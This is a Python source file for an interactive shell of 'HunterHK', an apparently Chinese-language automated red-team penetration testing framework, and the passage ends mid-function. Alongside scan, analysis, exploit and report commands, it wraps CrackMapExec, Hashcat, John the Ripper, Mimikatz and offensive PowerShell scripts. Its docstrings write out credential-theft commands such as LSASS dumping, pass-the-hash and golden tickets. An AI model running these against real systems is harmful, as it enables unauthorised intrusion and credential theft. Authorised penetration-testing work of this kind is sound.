#!/usr/bin/env python3
"""
HunterHK CLI - 交互式命令行界面
增强版：支持彩色输出、进度条、更好的提示和确认机制
"""
import cmd
import sys
import json
from pathlib import Path
from datetime import datetime
from typing import Optional

# 添加项目根目录到 Python 路径
sys.path.insert(0, str(Path(__file__).resolve().parent))

# 尝试导入 rich，如果失败则使用降级方案
try:
    from rich.console import Console
    from rich.table import Table
    from rich.panel import Panel
    from rich.progress import Progress, SpinnerColumn, TextColumn, BarColumn, TimeElapsedColumn
    from rich.prompt import Confirm, Prompt
    from rich.text import Text
    from rich import box
    RICH_AVAILABLE = True
except ImportError:
    RICH_AVAILABLE = False
    print("[!] rich 库未安装，使用降级模式。运行 'pip install rich' 获得更好的体验。")

from hunterhk.core.engine import HunterHKEngine
from hunterhk.core.auto_pentest import AutoPentestWorkflow
from hunterhk.core.redteam_tools import RedTeamToolsManager
from hunterhk.config.config import ConfigManager
from hunterhk.utils.logger import Logger


# 初始化 rich console
if RICH_AVAILABLE:
    console = Console()
else:
    console = None


class HunterHKShell(cmd.Cmd):
    """HunterHK 交互式命令行"""
    
    def __init__(self):
        super().__init__()
        self._show_welcome()
        self.engine = None
        self.workflow = None
        self.tools = None
        self.target = None
        self.ports = None
        self.config = ConfigManager()
        self.logger = Logger.get_logger()
        self.scan_results = None
        self.vulnerabilities = []
        self.exploit_results = []
        self.current_campaign = None
        self.credentials = []  # 存储获取的凭证
    
    def _show_welcome(self):
        """显示欢迎界面"""
        if RICH_AVAILABLE:
            welcome_text = Text()
            welcome_text.append("HunterHK", style="bold red")
            welcome_text.append(" - 红队自动渗透工具框架 ", style="bold")
            welcome_text.append("v2.0", style="bold green")
            
            console.print(Panel(
                welcome_text,
                border_style="blue",
                box=box.DOUBLE_EDGE
            ))
            
            # 显示快速开始提示
            tips_table = Table(show_header=False, box=None, padding=(0, 2))
            tips_table.add_column(style="cyan", width=20)
            tips_table.add_column(style="white")
            
            tips_table.add_row("workflows", "查看可用工作流模板")
            tips_table.add_row("tools", "查看集成红队工具")
            tips_table.add_row("help / ?", "查看可用命令")
            tips_table.add_row("quit / exit", "退出程序")
            
            console.print(tips_table)
            console.print()
        else:
            print("""
╔══════════════════════════════════════════════════════════╗
║                                                          ║
║    HunterHK - 红队自动渗透工具框架 v2.0                  ║    
║                                                          ║
║    输入 'workflows' 查看可用工作流模板                   ║
║    输入 'tools' 查看集成红队工具                         ║
║    输入 'help' 或 '?' 查看可用命令                       ║
║    输入 'quit' 或 'exit' 退出                            ║
║                                                          ║
╚══════════════════════════════════════════════════════════╝
            """)
    
    @property
    def prompt(self):
        """动态提示符，显示当前目标"""
        if self.target:
            if RICH_AVAILABLE:
                return f"[bold green]hunterhk[/bold green]([bold cyan]{self.target}[/bold cyan])> "
            else:
                return f"hunterhk({self.target})> "
        else:
            if RICH_AVAILABLE:
                return "[bold green]hunterhk[/bold green]> "
            else:
                return "hunterhk> "
    
    def _ensure_tools(self):
        """确保工具管理器已初始化"""
        if self.tools is None:
            try:
                self.tools = RedTeamToolsManager()
            except Exception as e:
                self._print_error(f"工具初始化失败: {e}")
                return False
        return True
    
    def _ensure_workflow(self):
        """确保工作流已初始化"""
        if self.workflow is None:
            try:
                self.workflow = AutoPentestWorkflow()
            except RuntimeError as e:
                self._print_error(str(e))
                return False
        return True
    
    def _print_success(self, message: str):
        """打印成功消息"""
        if RICH_AVAILABLE:
            console.print(f"[bold green][+][/bold green] {message}")
        else:
            print(f"[+] {message}")
    
    def _print_error(self, message: str, hint: str = ""):
        """打印错误消息，可附带提示"""
        if RICH_AVAILABLE:
            console.print(f"[bold red][!][/bold red] {message}")
            if hint:
                console.print(f"    [dim][TIP] {hint}[/dim]")
        else:
            print(f"[!] {message}")
            if hint:
                print(f"    提示: {hint}")
    
    def _print_info(self, message: str):
        """打印信息消息"""
        if RICH_AVAILABLE:
            console.print(f"[bold blue][*][/bold blue] {message}")
        else:
            print(f"[*] {message}")
    
    def _print_warning(self, message: str):
        """打印警告消息"""
        if RICH_AVAILABLE:
            console.print(f"[bold yellow][WARN][/bold yellow] {message}")
        else:
            print(f"[WARN] {message}")
    
    def _confirm_action(self, action: str, danger_level: str = "medium") -> bool:
        """确认危险操作
        
        Args:
            action: 操作描述
            danger_level: 危险级别 (low, medium, high)
            
        Returns:
            用户是否确认
        """
        if RICH_AVAILABLE:
            colors = {"low": "yellow", "medium": "orange3", "high": "red"}
            color = colors.get(danger_level, "yellow")
            
            console.print(f"\n[{color}][WARN] 即将执行: {action}[/{color}]")
            return Confirm.ask("是否继续?", default=False)
        else:
            print(f"\n[WARN] 即将执行: {action}")
            response = input("是否继续? (y/N): ").strip().lower()
            return response in ['y', 'yes']
    
    def _show_progress(self, description: str, total: int = 100):
        """创建进度条上下文管理器"""
        if RICH_AVAILABLE:
            return Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                BarColumn(),
                TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
                TimeElapsedColumn(),
            )
        else:
            return None
    
    def do_set(self, arg):
        """设置目标配置
        用法: set target <IP/域名>
              set ports <端口范围>
        示例: set target 192.168.1.100
              set ports 1-1000
        """
        args = arg.strip().split()
        if len(args) < 2:
            self._print_error("用法: set <target|ports> <值>", "使用 'set target 192.168.1.1' 设置目标")
            return
        
        param = args[0].lower()
        value = args[1]
        
        if param == "target":
            self.target = value
            self._print_success(f"目标已设置为: {value}")
        elif param == "ports":
            self.ports = value
            self._print_success(f"端口范围已设置为: {value}")
        else:
            self._print_error(f"未知参数: {param}", "可用参数: target, ports")
    
    def do_scan(self, arg):
        """执行端口扫描
        用法: scan [端口范围]
        示例: scan
              scan 1-1000
              scan 80,443,8080
        """
        if not self.target:
            self._print_error("请先设置目标", "使用 'set target <IP>' 设置目标")
            return
        
        ports = arg.strip() if arg.strip() else self.ports
        
        self._print_info(f"开始扫描目标: {self.target}")
        self._print_info(f"端口范围: {ports or '默认'}")
        
        try:
            if not self.engine:
                self.engine = HunterHKEngine()
            
            # 使用进度条显示扫描进度
            if RICH_AVAILABLE:
                with Progress(
                    SpinnerColumn(),
                    TextColumn("[progress.description]{task.description}"),
                    transient=True,
                ) as progress:
                    task = progress.add_task("[cyan]扫描中...", total=None)
                    self.scan_results = self.engine.run_scan_only(self.target, ports)
            else:
                self.scan_results = self.engine.run_scan_only(self.target, ports)
            
            # 显示扫描结果
            hosts = self.scan_results.get('hosts', [])
            self._print_success(f"扫描完成! 发现 {len(hosts)} 个主机")
            
            if RICH_AVAILABLE and hosts:
                # 使用表格显示结果
                table = Table(title="扫描结果", box=box.ROUNDED)
                table.add_column("主机", style="cyan")
                table.add_column("状态", style="green")
                table.add_column("开放端口", style="yellow")
                table.add_column("服务", style="magenta")
                
                for host in hosts:
                    open_ports = [p for p in host.get('ports', []) if p.get('state') == 'open']
                    services = ", ".join([f"{p.get('port')}/{p.get('service')}" for p in open_ports[:5]])
                    if len(open_ports) > 5:
                        services += f" (+{len(open_ports) - 5})"
                    
                    table.add_row(
                        host.get('ip'),
                        host.get('status', 'unknown'),
                        str(len(open_ports)),
                        services
                    )
                
                console.print(table)
            else:
                for host in hosts:
                    print(f"\n  主机: {host.get('ip')} ({host.get('hostname', 'N/A')})")
                    print(f"  状态: {host.get('status')}")
                    
                    open_ports = [p for p in host.get('ports', []) if p.get('state') == 'open']
                    print(f"  开放端口: {len(open_ports)}")
                    
                    for port in open_ports:
                        print(f"    - {port.get('port')}/{port.get('protocol')}: "
                              f"{port.get('service')} ({port.get('version', 'N/A')})")
            
        except Exception as e:
            self._print_error(f"扫描失败: {e}")
    
    def do_analyze(self, arg):
        """执行漏洞分析
        用法: analyze
        """
        if not self.scan_results:
            self._print_error("请先执行扫描", "使用 'scan' 命令扫描目标")
            return
        
        self._print_info("开始漏洞分析...")
        
        try:
            if not self.engine:
                self.engine = HunterHKEngine()
            
            # 使用进度条显示分析进度
            if RICH_AVAILABLE:
                with Progress(
                    SpinnerColumn(),
                    TextColumn("[progress.description]{task.description}"),
                    transient=True,
                ) as progress:
                    task = progress.add_task("[cyan]分析中...", total=None)
                    self.vulnerabilities = self.engine.run_analysis_only(self.scan_results)
            else:
                self.vulnerabilities = self.engine.run_analysis_only(self.scan_results)
            
            self._print_success(f"分析完成! 发现 {len(self.vulnerabilities)} 个潜在漏洞")
            
            if RICH_AVAILABLE and self.vulnerabilities:
                # 使用表格显示漏洞
                table = Table(title="漏洞列表", box=box.ROUNDED)
                table.add_column("#", style="dim", width=4)
                table.add_column("漏洞名称", style="cyan")
                table.add_column("CVE", style="dim")
                table.add_column("严重程度", justify="center")
                table.add_column("目标", style="yellow")
                
                severity_colors = {
                    "严重": "bold red",
                    "高危": "red",
                    "中危": "yellow",
                    "低危": "green"
                }
                
                for i, vuln in enumerate(self.vulnerabilities[:10], 1):  # 只显示前10个
                    severity = vuln.get('severity', 0)
                    if severity >= 9.0:
                        level = "严重"
                    elif severity >= 7.0:
                        level = "高危"
                    elif severity >= 4.0:
                        level = "中危"
                    else:
                        level = "低危"
                    
                    color = severity_colors.get(level, "white")
                    table.add_row(
                        str(i),
                        vuln.get('name', 'N/A')[:40],
                        vuln.get('cve', 'N/A'),
                        f"[{color}]{level} ({severity})[/{color}]",
                        f"{vuln.get('host', 'N/A')}:{vuln.get('port', 'N/A')}"
                    )
                
                console.print(table)
                
                if len(self.vulnerabilities) > 10:
                    console.print(f"[dim]... 还有 {len(self.vulnerabilities) - 10} 个漏洞未显示[/dim]")
            else:
                for i, vuln in enumerate(self.vulnerabilities, 1):
                    severity = vuln.get('severity', 0)
                    if severity >= 9.0:
                        level = "严重"
                    elif severity >= 7.0:
                        level = "高危"
                    elif severity >= 4.0:
                        level = "中危"
                    else:
                        level = "低危"
                    
                    print(f"\n  {i}. {vuln.get('name', 'N/A')}")
                    print(f"     CVE: {vuln.get('cve', 'N/A')}")
                    print(f"     严重程度: {severity} ({level})")
                    print(f"     目标: {vuln.get('host', 'N/A')}:{vuln.get('port', 'N/A')}")
                    print(f"     建议: {vuln.get('recommendation', 'N/A')}")
            
        except Exception as e:
            self._print_error(f"分析失败: {e}")
    
    def do_exploit(self, arg):
        """执行漏洞利用验证
        用法: exploit
        """
        if not self.vulnerabilities:
            self._print_error("请先执行分析", "使用 'analyze' 命令分析漏洞")
            return
        
        # 危险操作确认
        if not self._confirm_action("漏洞利用验证", danger_level="medium"):
            self._print_info("已取消操作")
            return
        
        self._print_info("开始漏洞利用验证...")
        
        try:
            if not self.engine:
                self.engine = HunterHKEngine()
            
            # 使用进度条显示利用进度
            if RICH_AVAILABLE:
                with Progress(
                    SpinnerColumn(),
                    TextColumn("[progress.description]{task.description}"),
                    transient=True,
                ) as progress:
                    task = progress.add_task("[cyan]利用验证中...", total=None)
                    self.exploit_results = self.engine.exploit.run_exploits(
                        self.target, 
                        self.vulnerabilities
                    )
            else:
                self.exploit_results = self.engine.exploit.run_exploits(
                    self.target, 
                    self.vulnerabilities
                )
            
            self._print_success(f"漏洞利用验证完成! 测试 {len(self.exploit_results)} 个漏洞")
            
            if RICH_AVAILABLE and self.exploit_results:
                # 使用表格显示结果
                table = Table(title="利用结果", box=box.ROUNDED)
                table.add_column("漏洞", style="cyan")
                table.add_column("状态", justify="center")
                table.add_column("详情", style="dim")
                
                for result in self.exploit_results:
                    exploitable = result.get('exploitable', None)
                    if exploitable is True:
                        status = "[bold green]可利用[/bold green]"
                    elif exploitable is False:
                        status = "[red]不可利用[/red]"
                    else:
                        status = "[yellow]需手动验证[/yellow]"
                    
                    table.add_row(
                        result.get('vulnerability', 'N/A')[:30],
                        status,
                        result.get('details', 'N/A')[:50]
                    )
                
                console.print(table)
            else:
                for result in self.exploit_results:
                    exploitable = result.get('exploitable', 'N/A')
                    status = "可利用" if exploitable else "不可利用" if exploitable is False else "需手动验证"
                    print(f"\n  漏洞: {result.get('vulnerability', 'N/A')}")
                    print(f"  状态: {status}")
                    print(f"  详情: {result.get('details', 'N/A')}")
            
        except Exception as e:
            self._print_error(f"漏洞利用失败: {e}")
    
    def do_report(self, arg):
        """生成渗透测试报告
        用法: report [输出目录]
        """
        if not self.scan_results:
            self._print_error("请先执行扫描", "使用 'scan' 命令扫描目标")
            return
        
        output_dir = arg.strip() if arg.strip() else None
        
        self._print_info("生成报告...")
        
        try:
            if not self.engine:
                self.engine = HunterHKEngine()
            
            report_data = {
                "target": self.target,
                "scan_time": datetime.now().isoformat(),
                "scan_results": self.scan_results,
                "vulnerabilities": self.vulnerabilities,
                "exploit_results": self.exploit_results
            }
            
            # 使用进度条显示报告生成进度
            if RICH_AVAILABLE:
                with Progress(
                    SpinnerColumn(),
                    TextColumn("[progress.description]{task.description}"),
                    transient=True,
                ) as progress:
                    task = progress.add_task("[cyan]生成报告中...", total=None)
                    report_path = self.engine.reporter.generate_report(report_data)
            else:
                report_path = self.engine.reporter.generate_report(report_data)
            
            self._print_success(f"报告已生成: {report_path}")
            
        except Exception as e:
            self._print_error(f"报告生成失败: {e}")
    
    def do_full(self, arg):
        """执行完整渗透测试流程
        用法: full [端口范围]
        """
        if not self.target:
            self._print_error("请先设置目标", "使用 'set target <IP>' 设置目标")
            return
        
        # 危险操作确认
        if not self._confirm_action(f"对 {self.target} 执行完整渗透测试", danger_level="high"):
            self._print_info("已取消操作")
            return
        
        ports = arg.strip() if arg.strip() else self.ports
        
        self._print_info(f"开始完整渗透测试: {self.target}")
        
        try:
            if not self.engine:
                self.engine = HunterHKEngine()
            
            # 使用进度条显示进度
            if RICH_AVAILABLE:
                with Progress(
                    SpinnerColumn(),
                    TextColumn("[progress.description]{task.description}"),
                    transient=True,
                ) as progress:
                    task = progress.add_task("[cyan]渗透测试中...", total=None)
                    report_path = self.engine.run_full_pentest(
                        target=self.target,
                        scan_ports=ports,
                        run_exploits=True
                    )
            else:
                report_path = self.engine.run_full_pentest(
                    target=self.target,
                    scan_ports=ports,
                    run_exploits=True
                )
            
            self._print_success("完整渗透测试完成!")
            self._print_success(f"报告路径: {report_path}")
            
            # 更新本地数据
            self.scan_results = self.engine.scan_results
            self.vulnerabilities = self.engine.vulnerability_list
            self.exploit_results = self.engine.exploit_results
            
        except Exception as e:
            self._print_error(f"渗透测试失败: {e}")
    
    def do_workflows(self, arg):
        """列出可用的工作流模板
        用法: workflows
        """
        if not self._ensure_workflow():
            return
        
        if RICH_AVAILABLE:
            console.print()
            console.print("[bold cyan]可用工作流模板[/bold cyan]", style="bold")
            
            for name, tpl in self.workflow.workflow_templates.items():
                console.print(f"\n[bold yellow][{name}][/]")
                console.print(f"  名称: {tpl['name']}")
                console.print(f"  描述: {tpl['description']}")
                console.print(f"  步骤数: {len(tpl['steps'])}")
                
                # 使用表格显示步骤
                table = Table(show_header=True, header_style="bold magenta", box=box.SIMPLE)
                table.add_column("序号", style="dim", width=6)
                table.add_column("步骤名称")
                
                for i, step in enumerate(tpl['steps'], 1):
                    step_name = step.name if hasattr(step, 'name') else step.get('name', 'Unknown')
                    table.add_row(str(i), step_name)
                
                console.print(table)
        else:
            print("\n" + "="*60)
            print("  可用工作流模板")
            print("="*60)
            
            for name, tpl in self.workflow.workflow_templates.items():
                print(f"\n  [{name}]")
                print(f"  名称: {tpl['name']}")
                print(f"  描述: {tpl['description']}")
                print(f"  步骤数: {len(tpl['steps'])}")
                for i, step in enumerate(tpl['steps'], 1):
                    step_name = step.name if hasattr(step, 'name') else step.get('name', 'Unknown')
                    print(f"    {i}. {step_name}")
        
        print()
    
    def do_campaign(self, arg):
        """创建并执行渗透测试活动
        用法: campaign <模板> <目标> [活动名称]
        示例: campaign full_pentest 192.168.1.100
              campaign quick_scan 10.0.0.1 my_test
              campaign internal_network 192.168.1.0/24
        """
        if not self._ensure_workflow():
            return
        
        args = arg.strip().split()
        if len(args) < 2:
            self._print_error("用法: campaign <模板> <目标> [活动名称]", "使用 'workflows' 查看可用模板")
            print("\n可用模板:")
            for name in self.workflow.workflow_templates:
                print(f"  - {name}")
            return
        
        template = args[0]
        target = args[1]
        name = args[2] if len(args) > 2 else f"{template}_{datetime.now().strftime('%Y%m%d_%H%M%S')}"
        
        if template not in self.workflow.workflow_templates:
            self._print_error(f"未知模板: {template}", "使用 'workflows' 查看可用模板列表")
            return
        
        self._print_info(f"创建活动: {name}")
        self._print_info(f"模板: {template}")
        self._print_info(f"目标: {target}")
        
        try:
            self.current_campaign = self.workflow.create_campaign(
                name=name,
                target=target,
                template=template
            )
            
            self._print_success("活动已创建!")
            self._print_info("输入 'run' 开始执行")
            
        except Exception as e:
            self._print_error(f"创建活动失败: {e}")
    
    def do_run(self, arg):
        """执行当前活动
        用法: run
        """
        if not self.current_campaign:
            self._print_error("没有活动可执行", "使用 'campaign <模板> <目标>' 创建活动")
            return
        
        self._print_info(f"开始执行活动: {self.current_campaign.name}")
        self._print_info(f"目标: {self.current_campaign.target}")
        self._print_info(f"步骤数: {len(self.current_campaign.workflow)}")
        print("\n按 Ctrl+C 可随时中断\n")
        
        try:
            results = self.workflow.run_campaign(self.current_campaign)
            
            print(f"\n{'='*60}")
            self._print_success(f"活动完成! 状态: {self.current_campaign.status}")
            print(f"{'='*60}")
            
            # 显示结果摘要
            for step_name, step_result in results.items():
                status = step_result.get('status', 'unknown')
                status_icon = "[+]" if status == "success" else "[!]"
                print(f"  {status_icon} {step_name}: {status}")
            
            # 更新本地数据
            state = self.workflow.workflow_state
            self.scan_results = state.get("scan_results")
            self.vulnerabilities = state.get("vulnerabilities", [])
            self.exploit_results = state.get("exploit_results", [])
            
        except KeyboardInterrupt:
            print("\n[!] 用户中断执行")
            self.current_campaign.status = "interrupted"
        except Exception as e:
            print(f"\n[!] 执行失败: {e}")
            self.current_campaign.status = "failed"
    
    def do_status(self, arg):
        """显示当前活动状态
        用法: status
        """
        if not self.current_campaign:
            self._print_error("没有活动", "使用 'campaign' 命令创建活动")
            return
        
        if RICH_AVAILABLE:
            # 显示活动基本信息
            console.print()
            console.print(f"[bold cyan]活动:[/] {self.current_campaign.name}")
            console.print(f"[bold cyan]目标:[/] {self.current_campaign.target}")
            
            # 状态用颜色区分
            status_colors = {
                "running": "green",
                "completed": "blue",
                "failed": "red",
                "paused": "yellow",
                "pending": "dim"
            }
            status_color = status_colors.get(self.current_campaign.status, "white")
            console.print(f"[bold cyan]状态:[/] [{status_color}]{self.current_campaign.status}[/{status_color}]")
            console.print(f"[bold cyan]创建时间:[/] {self.current_campaign.created_at}")
            
            # 工作流步骤
            if self.current_campaign.workflow:
                console.print("\n[bold]工作流步骤:[/]")
                table = Table(show_header=True, header_style="bold magenta", box=box.SIMPLE)
                table.add_column("#", style="dim", width=4)
                table.add_column("步骤", style="cyan")
                table.add_column("状态", justify="center", width=10)
                
                for i, step in enumerate(self.current_campaign.workflow, 1):
                    step_name = step.name if hasattr(step, 'name') else step.get('name', 'Unknown')
                    enabled = step.enabled if hasattr(step, 'enabled') else step.get('enabled', True)
                    status = "[green]启用[/]" if enabled else "[dim]禁用[/]"
                    table.add_row(str(i), step_name, status)
                
                console.print(table)
            
            # 执行结果
            if self.current_campaign.results:
                console.print("\n[bold]执行结果:[/]")
                for step_name, result in self.current_campaign.results.items():
                    status = result.get('status', 'unknown')
                    if status == 'success':
                        console.print(f"  [green][OK][/] {step_name}: [green]{status}[/]")
                    elif status == 'failed':
                        console.print(f"  [red][FAIL][/] {step_name}: [red]{status}[/]")
                    else:
                        console.print(f"  [yellow]?[/] {step_name}: [yellow]{status}[/]")
        else:
            print(f"\n{'='*60}")
            print(f"  活动: {self.current_campaign.name}")
            print(f"  目标: {self.current_campaign.target}")
            print(f"  状态: {self.current_campaign.status}")
            print(f"  创建时间: {self.current_campaign.created_at}")
            print(f"{'='*60}")
            
            print(f"\n工作流步骤:")
            for i, step in enumerate(self.current_campaign.workflow, 1):
                step_name = step.name if hasattr(step, 'name') else step.get('name', 'Unknown')
                enabled = step.enabled if hasattr(step, 'enabled') else step.get('enabled', True)
                status_icon = "[+]" if enabled else "[-]"
                print(f"  {status_icon} {i}. {step_name}")
            
            if self.current_campaign.results:
                print(f"\n执行结果:")
                for step_name, result in self.current_campaign.results.items():
                    status = result.get('status', 'unknown')
                    print(f"  - {step_name}: {status}")
        
        print()
    
    def do_campaigns(self, arg):
        """列出所有活动
        用法: campaigns
        """
        if not self.workflow or not self.workflow.campaigns:
            print("[!] 没有活动记录")
            return
        
        print(f"\n{'='*60}")
        print(f"  活动列表 ({len(self.workflow.campaigns)})")
        print(f"{'='*60}")
        
        for i, camp in enumerate(self.workflow.campaigns, 1):
            current = ">>>" if camp == self.current_campaign else "   "
            print(f"\n  {current} {i}. {camp.name}")
            print(f"      目标: {camp.target}")
            print(f"      状态: {camp.status}")
            print(f"      创建: {camp.created_at}")
        
        print()
    
    def do_risk(self, arg):
        """显示风险评估
        用法: risk
        """
        if not self._ensure_workflow():
            return
        
        vulns = self.workflow.workflow_state.get("vulnerabilities", [])
        
        if not vulns:
            print("[!] 没有漏洞数据，请先执行扫描和分析")
            return
        
        dist = self.workflow._calculate_severity_dist(vulns)
        risk_level = self.workflow._calculate_risk_level(vulns)
        
        risk_colors = {
            "critical": ("严重", "!!!"),
            "high": ("高危", "!!"),
            "medium": ("中危", "!"),
            "low": ("低危", "")
        }
        
        risk_name, risk_icon = risk_colors.get(risk_level, ("未知", ""))
        
        print(f"\n{'='*60}")
        print(f"  风险评估报告")
        print(f"{'='*60}")
        print(f"\n  风险等级: {risk_name} {risk_icon}")
        print(f"  漏洞总数: {len(vulns)}")
        
        print(f"\n  严重程度分布:")
        print(f"    严重 (9.0-10.0): {dist['critical']}")
        print(f"    高危 (7.0-8.9):  {dist['high']}")
        print(f"    中危 (4.0-6.9):  {dist['medium']}")
        print(f"    低危 (0.0-3.9):  {dist['low']}")
        
        # 显示Top 5漏洞
        sorted_vulns = sorted(vulns, key=lambda x: x.get('severity', 0), reverse=True)
        print(f"\n  Top 5 漏洞:")
        for i, vuln in enumerate(sorted_vulns[:5], 1):
            print(f"    {i}. {vuln.get('name', 'N/A')} (CVSS: {vuln.get('severity', 0)})")
        
        print()
    
    def do_tools(self, arg):
        """列出所有集成的红队工具
        用法: tools
        """
        if not self._ensure_tools():
            return
        
        tools = self.tools.list_tools()
        
        if RICH_AVAILABLE:
            console.print()
            console.print("[bold cyan]HunterHK 集成红队工具[/bold cyan]", style="bold")
            
            # 按类别分组
            categories = {
                "credential": "凭证攻击工具",
                "exploit": "漏洞利用工具",
                "post_exploit": "后渗透工具",
                "utility": "辅助工具"
            }
            
            for cat, cat_name in categories.items():
                cat_tools = {name: info for name, info in tools.items() if info['category'] == cat}
                if cat_tools:
                    console.print(f"\n[bold yellow]{cat_name}:[/]")
                    
                    # 使用表格显示工具
                    table = Table(show_header=True, header_style="bold magenta", box=box.SIMPLE)
                    table.add_column("工具名称", style="cyan", width=20)
                    table.add_column("状态", justify="center", width=10)
                    table.add_column("描述")
                    
                    for name, info in cat_tools.items():
                        status = "[green]可用[/]" if info['enabled'] else "[red]不可用[/]"
                        table.add_row(name, status, info['description'])
                    
                    console.print(table)
        else:
            print("\n" + "="*70)
            print("  HunterHK 集成红队工具")
            print("="*70)
            
            # 按类别分组
            categories = {
                "credential": "凭证攻击工具",
                "exploit": "漏洞利用工具",
                "post_exploit": "后渗透工具",
                "utility": "辅助工具"
            }
            
            for cat, cat_name in categories.items():
                cat_tools = {name: info for name, info in tools.items() if info['category'] == cat}
                if cat_tools:
                    print(f"\n  {cat_name}:")
                    print("  " + "-"*60)
                    for name, info in cat_tools.items():
                        status = "[可用]" if info['enabled'] else "[不可用]"
                        print(f"    {name:20s} {status:8s} {info['description']}")
        
        print()
    
    def do_cme(self, arg):
        """运行CrackMapExec
        用法: cme <协议> <目标> [选项]
        示例: cme smb 192.168.1.100 -u admin -p password
              cme smb 192.168.1.0/24 -u admin -H aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0
              cme mssql 192.168.1.100 -u admin -p password -q "SELECT @@version"
        """
        if not self._ensure_tools():
            return
        
        args = arg.strip().split()
        if len(args) < 2:
            print("[!] 用法: cme <协议> <目标> [选项]")
            print("\n支持的协议: smb, mssql, winrm, ldap, rdp, ssh, ftp")
            return
        
        protocol = args[0]
        target = args[1]
        options = args[2:] if len(args) > 2 else []
        
        print(f"\n[*] 运行 CrackMapExec ({protocol}) 对 {target}...")
        
        result = self.tools.run_crackmapexec(target, protocol, options=options)
        
        if result.get('success'):
            print(f"\n{result.get('stdout', '')}")
        else:
            print(f"\n[!] 执行失败: {result.get('error', result.get('stderr', ''))}")
    
    def do_hashcat(self, arg):
        """运行Hashcat破解哈希
        用法: hashcat <模式> <哈希文件> <字典文件> [选项]
        示例: hashcat 1000 hashes.txt rockyou.txt
              hashcat 1000 hashes.txt rockyou.txt --force
        常见模式: 1000=NTLM, 100=MD5, 3000=MySQL, 5600=NetNTLMv2
        """
        if not self._ensure_tools():
            return
        
        args = arg.strip().split()
        if len(args) < 3:
            print("[!] 用法: hashcat <模式> <哈希文件> <字典文件> [选项]")
            print("\n常见模式:")
            print("  1000  - NTLM")
            print("  100   - MD5")
            print("  3000  - MySQL")
            print("  5600  - NetNTLMv2")
            print("  1800  - SHA-512 (Unix)")
            return
        
        mode = int(args[0])
        hash_file = args[1]
        wordlist = args[2]
        options = args[3:] if len(args) > 3 else []
        
        print(f"\n[*] 运行 Hashcat (模式: {mode})...")
        
        result = self.tools.run_hashcat(mode, hash_file, wordlist, options=options)
        
        if result.get('success'):
            print(f"\n{result.get('stdout', '')}")
        else:
            print(f"\n[!] 执行失败: {result.get('error', result.get('stderr', ''))}")
    
    def do_john(self, arg):
        """运行John the Ripper破解哈希
        用法: john <哈希文件> [--wordlist=字典] [--format=格式]
        示例: john hashes.txt --wordlist=rockyou.txt
              john hashes.txt --format=NT
        """
        if not self._ensure_tools():
            return
        
        args = arg.strip().split()
        if len(args) < 1:
            print("[!] 用法: john <哈希文件> [--wordlist=字典] [--format=格式]")
            return
        
        hash_file = args[0]
        wordlist = ""
        format = ""
        options = []
        
        for arg in args[1:]:
            if arg.startswith("--wordlist="):
                wordlist = arg.split("=", 1)[1]
            elif arg.startswith("--format="):
                format = arg.split("=", 1)[1]
            else:
                options.append(arg)
        
        print(f"\n[*] 运行 John the Ripper...")
        
        result = self.tools.run_john(hash_file, wordlist, format, options)
        
        if result.get('success'):
            print(f"\n{result.get('stdout', '')}")
        else:
            print(f"\n[!] 执行失败: {result.get('error', result.get('stderr', ''))}")
    
    def do_mimikatz(self, arg):
        """运行Mimikatz凭证提取
        
        Mimikatz是Windows后渗透工具，用于从内存中提取凭证、哈希、PIN和Kerberos票据。
        
        用法:
          mimikatz                                    - 默认凭证提取
          mimikatz <命令1> <命令2> ...                - 执行指定命令
          mimikatz -i                                 - 启动交互式控制台
        
        常用命令:
          privilege::debug                            - 提升Debug权限 (必需)
          sekurlsa::logonpasswords                    - 从LSASS内存提取凭证
          sekurlsa::logonpasswords full               - 完整导出用户凭据
          lsadump::sam                                - 从SAM提取本地用户哈希
          sekurlsa::pth /user:Admin /domain:DOMAIN /ntlm:HASH /run:cmd.exe - Pass-the-Hash
          kerberos::golden                            - Golden Ticket攻击
          sekurlsa::tickets /export                   - 导出Kerberos票据
        
        示例:
          mimikatz                                    # 默认凭证提取
          mimikatz privilege::debug sekurlsa::logonpasswords exit
          mimikatz lsadump::sam exit
          mimikatz -i                                 # 交互式模式
        """
        if not self._ensure_tools():
            return
        
        # 交互式模式
        if arg.strip() == "-i":
            print("\n[*] 启动 Mimikatz 交互式控制台...")
            print("[!] 注意: Mimikatz需要管理员权限")
            print("\n常用命令:")
            print("  privilege::debug                  - 提升Debug权限")
            print("  sekurlsa::logonpasswords          - 提取凭证")
            print("  lsadump::sam                      - 提取SAM哈希")
            print("  sekurlsa::pth /user:X /ntlm:Y     - Pass-the-Hash")
            print("  exit                              - 退出")
            
            result = self.tools.run_mimikatz(interactive=True)
            
            if result.get('success'):
                print(f"\n[+] Mimikatz已启动")
            else:
                print(f"\n[!] 启动失败: {result.get('error', '未知错误')}")
            return
        
        # 命令行模式
        if arg.strip():
            # 解析命令 (支持引号包裹的命令)
            import re
            commands = re.findall(r'"([^"]+)"|(\S+)', arg)
            commands = [c[0] if c[0] else c[1] for c in commands]
        else:
            # 默认命令
            commands = ['"privilege::debug"', '"sekurlsa::logonpasswords full"', 'exit']
        
        print(f"\n[*] 运行 Mimikatz...")
        print("[!] 注意: Mimikatz需要管理员权限")
        
        result = self.tools.run_mimikatz(commands=commands)
        
        if result.get('success'):
            print(f"\n{result.get('stdout', '')}")
        else:
            print(f"\n[!] 执行失败: {result.get('error', result.get('stderr', ''))}")
    
    def do_psexec(self, arg):
        """运行PowerShell脚本
        用法: psexec <脚本集> <脚本名> [参数]
        示例: psexec powershell_suite Invoke-MS16-032.ps1
              psexec redteam_powershell Invoke-ADPasswordBruteForce.ps1
              psexec list  (列出可用脚本)
        """
        if not self._ensure_tools():
            return
        
        args = arg.strip().split()
        
        if not args or args[0] == "list":
            print("\n可用的PowerShell脚本:")
            print("\n  PowerShell Suite:")
            for script in self.tools.list_powershell_scripts("powershell_suite"):
                print(f"    - {script}")
            print("\n  RedTeam PowerShell Scripts:")
            for script in self.tools.list_powershell_scripts("redteam_powershell"):
                print(f"    - {script}")
            return
        
        if len(args) < 2:
            print("[!] 用法: psexec <脚本集> <脚本名> [参数]")
            print("  脚本集: powershell_suite, redteam_powershell")
            return
        
        suite = args[0]
        script_name = args[1]
        arguments = args[2:] if len(args) > 2 else []
        
        print(f"\n[*] 运行 PowerShell脚本: {script_name}...")
        
        result = self.tools.run_powershell_script(script_name, suite, arguments)
        
        if result.get('success'):
            print(f"\n{result.get('stdout', '')}")
        else:
